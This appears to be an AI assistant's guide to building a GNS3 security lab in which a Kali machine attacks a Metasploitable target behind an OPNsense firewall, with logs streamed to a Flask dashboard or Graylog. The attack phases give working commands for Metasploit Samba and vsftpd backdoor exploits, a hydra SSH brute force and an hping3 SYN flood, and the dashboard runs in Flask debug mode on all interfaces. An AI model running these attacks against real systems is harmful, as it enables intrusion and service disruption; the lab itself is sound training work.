# Simple Attack-Defense-Monitor Lab in GNS3

## Overview
A streamlined GNS3 lab demonstrating attack detection and monitoring with visual log analysis.

## Lab Topology (Simplified)

```
                    [Attack Network]              [Protected Network]
                    192.168.1.0/24                192.168.2.0/24
                           |                             |
                    [Kali Linux] --------→ [OPNsense Firewall] --------→ [Metasploitable]
                    192.168.1.10            (Bridges networks)            192.168.2.100
                                                   |
                                                   | syslog (UDP 514)
                                                   ↓
                                         [Syslog Server + Web GUI]
                                         192.168.50.10
                                         - Real-time log viewer
                                         - Attack visualization
                                         - Alert dashboard
```

## Components Required

### 1. Virtual Machines
- **Kali Linux** (Attacker) - 2GB RAM
- **OPNsense** (Firewall) - 2GB RAM  
- **Metasploitable 2** (Victim) - 512MB RAM
- **Ubuntu Server** (Log Server) - 2GB RAM

### 2. Why This Configuration?

| Component | Purpose | Advantage |
|-----------|---------|-----------|
| Kali | Attack generation | Pre-loaded with all tools |
| OPNsense | Firewall & logging | Built-in web GUI, easier than Cisco ASA |
| Metasploitable | Vulnerable target | Many exploitable services |
| Ubuntu + GUI | Log visualization | Custom web dashboard |

## Step-by-Step Setup

### Phase 1: Build Topology in GNS3

1. **Create Project**: `Security_Lab_Simple`

2. **Add Devices**:
   - 2x Ethernet Switch
   - 1x Kali Linux VM
   - 1x OPNsense VM (3 network adapters)
   - 1x Metasploitable VM
   - 1x Ubuntu Server VM

3. **Connections**:
   ```
   Switch1 (Attack) ← Kali Linux
   Switch1 ← OPNsense WAN (em0)
   
   Switch2 (Victim) ← Metasploitable
   Switch2 ← OPNsense LAN (em1)
   
   Switch3 (Management) ← Ubuntu Server
   Switch3 ← OPNsense OPT1 (em2)
   ```

### Phase 2: Configure Network

#### Kali Linux (Attacker)
```bash
# Set IP
sudo ip addr add 192.168.1.10/24 dev eth0
sudo ip link set eth0 up
sudo ip route add default via 192.168.1.1

# Make persistent
sudo nano /etc/network/interfaces
```
Add:
```
auto eth0
iface eth0 inet static
    address 192.168.1.10
    netmask 255.255.255.0
    gateway 192.168.1.1
```

#### OPNsense (Firewall) - Console Configuration
```
1) Assign Interfaces
   WAN: em0 (to attackers)
   LAN: em1 (to victims)
   OPT1: em2 (management)

2) Set Interface IPs
   WAN (em0): 192.168.1.1/24
   LAN (em1): 192.168.2.1/24
   OPT1 (em2): 192.168.50.20/24
```

#### Metasploitable (Victim)
```bash
# Login: msfadmin/msfadmin
sudo ifconfig eth0 192.168.2.100 netmask 255.255.255.0 up
sudo route add default gw 192.168.2.1
```

#### Ubuntu Syslog Server
```bash
# Set IP
sudo nano /etc/netplan/00-installer-config.yaml
```
```yaml
network:
  version: 2
  ethernets:
    ens160:
      addresses: [192.168.50.10/24]
      nameservers:
        addresses: [8.8.8.8]
```
```bash
sudo netplan apply
```

### Phase 3: Configure OPNsense Firewall

1. **Access Web GUI**: `https://192.168.50.20`
   - Login: `root` / (your password)

2. **Enable Syslog** (System → Settings → Logging/Targets)
   - Enable remote syslog
   - Server: `192.168.50.10:514`
   - Protocol: UDP
   - Application: All
   - Levels: All

3. **Configure Firewall Rules** (Firewall → Rules)
   
   **WAN Rules** (from attackers):
   - Block rule for port 22 (SSH) - **Log it**
   - Block rule for port 3389 (RDP) - **Log it**
   - Allow ICMP - **Log it**
   - Allow HTTP/HTTPS - **Log it**
   - Default deny all - **Log it**

   **LAN Rules** (from victims - if you want to test both directions):
   - Allow all outbound - **Log it**

4. **Enable Logging** (Firewall → Settings → Advanced)
   - ✓ Log firewall default blocks
   - ✓ Log packets matched from default pass rules

### Phase 4: Set Up Log Server with Web GUI

#### Install Rsyslog
```bash
sudo apt update
sudo apt install rsyslog -y

# Configure to receive logs
sudo nano /etc/rsyslog.conf
```

Uncomment:
```
module(load="imudp")
input(type="imudp" port="514")
```

Create firewall log file:
```bash
sudo nano /etc/rsyslog.d/10-firewall.conf
```
```
:hostname, contains, "OPNsense" /var/log/firewall.log
:hostname, contains, "OPNsense" ~
```

```bash
sudo systemctl restart rsyslog
sudo ufw allow 514/udp
sudo ufw enable
```

#### Install Web-Based Log Viewer (Option A: Simple Python Server)

Create real-time log viewer:
```bash
sudo nano /opt/log-viewer.py
```

```python
#!/usr/bin/env python3
from flask import Flask, render_template, Response
import subprocess
import time

app = Flask(__name__)

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/logs')
def logs():
    def generate():
        proc = subprocess.Popen(['tail', '-f', '/var/log/firewall.log'],
                              stdout=subprocess.PIPE,
                              stderr=subprocess.PIPE)
        while True:
            line = proc.stdout.readline()
            if line:
                yield f"data: {line.decode()}\n\n"
            time.sleep(0.1)
    
    return Response(generate(), mimetype='text/event-stream')

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True)
```

Create web interface:
```bash
sudo mkdir -p /opt/templates
sudo nano /opt/templates/index.html
```

```html
<!DOCTYPE html>
<html>
<head>
    <title>Firewall Log Monitor</title>
    <style>
        body {
            font-family: 'Courier New', monospace;
            background: #1e1e1e;
            color: #00ff00;
            padding: 20px;
        }
        h1 {
            color: #00ff00;
            text-align: center;
        }
        #log-container {
            background: #000;
            border: 2px solid #00ff00;
            padding: 20px;
            height: 600px;
            overflow-y: scroll;
            font-size: 12px;
        }
        .log-entry {
            margin: 5px 0;
            padding: 5px;
        }
        .block { color: #ff4444; }
        .allow { color: #44ff44; }
        .warning { color: #ffaa00; }
    </style>
</head>
<body>
    <h1>🛡️ Firewall Log Monitor</h1>
    <div id="log-container"></div>

    <script>
        const logContainer = document.getElementById('log-container');
        const eventSource = new EventSource('/logs');

        eventSource.onmessage = function(event) {
            const entry = document.createElement('div');
            entry.className = 'log-entry';
            
            // Color code based on content
            if (event.data.includes('block') || event.data.includes('deny')) {
                entry.className += ' block';
            } else if (event.data.includes('allow') || event.data.includes('pass')) {
                entry.className += ' allow';
            }
            
            entry.textContent = event.data;
            logContainer.appendChild(entry);
            
            // Auto-scroll to bottom
            logContainer.scrollTop = logContainer.scrollHeight;
            
            // Keep only last 100 entries
            if (logContainer.children.length > 100) {
                logContainer.removeChild(logContainer.firstChild);
            }
        };
    </script>
</body>
</html>
```

Install Flask and start:
```bash
sudo apt install python3-pip -y
sudo pip3 install flask
sudo python3 /opt/log-viewer.py
```

Access dashboard: `http://192.168.50.10:5000`

#### Alternative: Graylog (Advanced SIEM)

For a more professional solution, use Graylog:
```bash
# Install Docker
sudo apt install docker.io docker-compose -y

# Create docker-compose.yml
sudo nano /opt/docker-compose.yml
```

```yaml
version: '3'
services:
  mongodb:
    image: mongo:4.4
    
  elasticsearch:
    image: docker.elastic.co/elasticsearch/elasticsearch-oss:7.10.2
    environment:
      - "ES_JAVA_OPTS=-Xms512m -Xmx512m"
      
  graylog:
    image: graylog/graylog:4.3
    environment:
      - GRAYLOG_HTTP_EXTERNAL_URI=http://192.168.50.10:9000/
    ports:
      - "9000:9000"
      - "514:514/udp"
    depends_on:
      - mongodb
      - elasticsearch
```

```bash
cd /opt
sudo docker-compose up -d
```

Access Graylog: `http://192.168.50.10:9000`

### Phase 5: Testing & Attack Simulation

#### Test 1: Basic Connectivity
```bash
# From Kali
ping 192.168.2.100
```

Check logs on Ubuntu:
```bash
sudo tail -f /var/log/firewall.log
```

#### Test 2: Port Scan (Should Generate Logs)
```bash
# From Kali
nmap -p 1-1000 192.168.2.100
```

#### Test 3: Blocked Service (Should Block & Log)
```bash
# From Kali - Try SSH (blocked in firewall)
ssh 192.168.2.100
```

#### Test 4: Allowed Service
```bash
# From Kali - Try HTTP (allowed)
curl http://192.168.2.100
```

#### Test 5: Vulnerability Exploitation
```bash
# From Kali
msfconsole
use exploit/multi/samba/usermap_script
set RHOSTS 192.168.2.100
set LHOST 192.168.1.10
exploit
```

Watch real-time logs in web dashboard!

### Phase 6: Attack Scenarios for Demonstration

#### Scenario 1: Port Scan Detection
```bash
# Kali
nmap -sS -p- 192.168.2.100
```
**Expected**: Hundreds of connection attempts logged

#### Scenario 2: Brute Force Attack
```bash
# Kali
hydra -l msfadmin -P /usr/share/wordlists/rockyou.txt ssh://192.168.2.100
```
**Expected**: Multiple failed authentication attempts

#### Scenario 3: Exploiting Known Vulnerability
```bash
# Kali - Exploit FTP backdoor
msfconsole -q -x "use exploit/unix/ftp/vsftpd_234_backdoor; set RHOSTS 192.168.2.100; exploit"
```
**Expected**: Successful connection logged

#### Scenario 4: DDoS Simulation
```bash
# Kali - SYN flood (be careful!)
sudo hping3 -S --flood -p 80 192.168.2.100
```
**Expected**: Massive number of SYN packets logged

## Advantages of This Setup

1. **Simplicity**: One firewall, clear attack path
2. **Visual Feedback**: Real-time web dashboard
3. **Educational**: Clear cause-and-effect
4. **Scalable**: Can add more complexity later

## Comparison: Why OPNsense Over Cisco ASA?

| Feature | OPNsense | Cisco ASA |
|---------|----------|-----------|
| Cost | Free | Requires license |
| GUI | Modern web interface | ASDM (Java-based) |
| Learning Curve | Easier | Steeper |
| Configuration | Point-and-click | CLI-heavy |
| Perfect for | Education, SMB | Enterprise |

## Next Steps: Enhancements

Once basic lab works:
1. ✅ Add IDS/IPS (Suricata in OPNsense)
2. ✅ Add alerting (email/Slack notifications)
3. ✅ Add traffic graphs
4. ✅ Add geolocation of attacker IPs
5. ✅ Add automated blocking rules

## Troubleshooting

### No logs appearing?
```bash
# Check rsyslog is listening
sudo netstat -ulnp | grep 514

# Check OPNsense can reach log server
# From OPNsense: Diagnostics → Ping → 192.168.50.10

# Manual test
logger -n 192.168.50.10 -P 514 "Test message"
```

### Can't access web dashboard?
```bash
# Check Flask is running
sudo netstat -tlnp | grep 5000

# Check firewall
sudo ufw allow 5000/tcp
```

### Attacks not working?
```bash
# Verify routing from Kali
ip route show

# Check Metasploitable services
nmap -sV 192.168.2.100
```

## Resource Requirements

**Total RAM needed**: ~7GB
- GNS3 VM: 2GB
- Kali: 2GB
- OPNsense: 2GB
- Metasploitable: 512MB
- Ubuntu Log Server: 2GB

**Minimum Host System**: 16GB RAM, 4-core CPU

---

## Conclusion

This simplified topology gives you:
- ✅ Clear attack flow
- ✅ Visual log monitoring
- ✅ Easy to understand
- ✅ Professional appearance
- ✅ Room to expand

**You already have most components configured!** Just need to:
1. Remove Cisco ASA from topology (or keep for comparison)
2. Add the web-based log viewer
3. Configure firewall rules to log everything

Would you like me to help you set up the web dashboard or modify your existing scripts?




















